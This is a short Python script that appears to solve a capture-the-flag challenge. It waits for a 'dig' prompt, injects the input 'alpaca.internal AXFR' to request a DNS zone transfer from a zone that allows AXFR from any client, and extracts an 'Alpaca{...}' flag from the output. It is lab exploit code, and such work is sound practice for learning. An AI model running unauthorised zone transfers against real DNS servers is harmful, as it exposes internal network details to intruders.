import re
import sys

PROMPT = b"$ dig "
# server.py runs: dig @dns <shlex.split(input)>
# The zone allows AXFR from any client, so ask for a zone transfer.
PAYLOAD = b"alpaca.internal AXFR\n"
FLAG_RE = re.compile(rb"Alpaca\{[^}\s]*\}")


def main() -> int:
    stdin = sys.stdin.buffer
    buf = b""
    while PROMPT not in buf:
        ch = stdin.read(1)
        if not ch:
            print("no prompt seen", file=sys.stderr)
            return 1
        buf += ch
    sys.stdout.buffer.write(PAYLOAD)
    sys.stdout.buffer.flush()
    out = stdin.read()
    m = FLAG_RE.search(out)
    if not m:
        sys.stderr.write(out.decode("utf-8", "replace"))
        print("flag not found in AXFR output", file=sys.stderr)
        return 1
    print(m.group(0).decode(), file=sys.stderr)
    return 0


if __name__ == "__main__":
    sys.exit(main())
